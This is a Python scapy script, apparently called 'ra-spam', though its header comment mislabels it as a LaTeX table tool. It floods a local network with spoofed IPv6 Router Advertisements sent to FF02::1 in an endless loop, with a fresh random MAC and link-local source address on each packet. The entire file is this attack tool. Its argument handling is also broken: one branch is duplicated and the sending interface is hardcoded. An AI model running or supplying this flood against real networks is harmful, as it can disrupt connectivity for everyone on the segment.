#! /usr/bin/env python
# arping2tex : arpings a network and outputs a LaTeX table as a result

import sys
import utils.utils as utils

from scapy.all import *


srcint = ""
srcaddr = ""
dstaddr = ""

if len(sys.argv) == 1:
    print("Usage: python3 ra-spam <src interface> <src addr> <dst addr>")

elif len(sys.argv) == 2:
    srcint = sys.argv[1]

elif len(sys.argv) == 3:
    srcaddr = sys.argv[2]

elif len(sys.argv) == 2:
    dstaddr = sys.argv[1]

#Edit Me!!!
randomAddr = True
v6Prefix = "fe80::"
v6PrefixLen = 32

randomMac = True
srcmac = src=utils.genRandMac()


if srcint == "":
    srcint = conf.iface

if srcaddr == "":
    srcaddr = utils.genRandv6Addr(prefix=v6Prefix, prefix_len=v6PrefixLen)

if dstaddr == "":
    dstaddr = "FF02::1"



while True:
    if randomAddr:
        srcaddr = utils.genRandv6Addr(prefix="fe80::", prefix_len=32)
        print(f'New Source v6 address!: {srcaddr}')
    if randomMac:
        srcmac = utils.genRandMac()
        print(f'New Source Mac address!: {srcmac}')
    
    router_advertisement = Ether(src=srcmac)/IPv6(src=srcaddr, dst=dstaddr)/ICMPv6ND_RA(routerlifetime=0, reachabletime=0)
    
    sendp(router_advertisement, iface="en7")




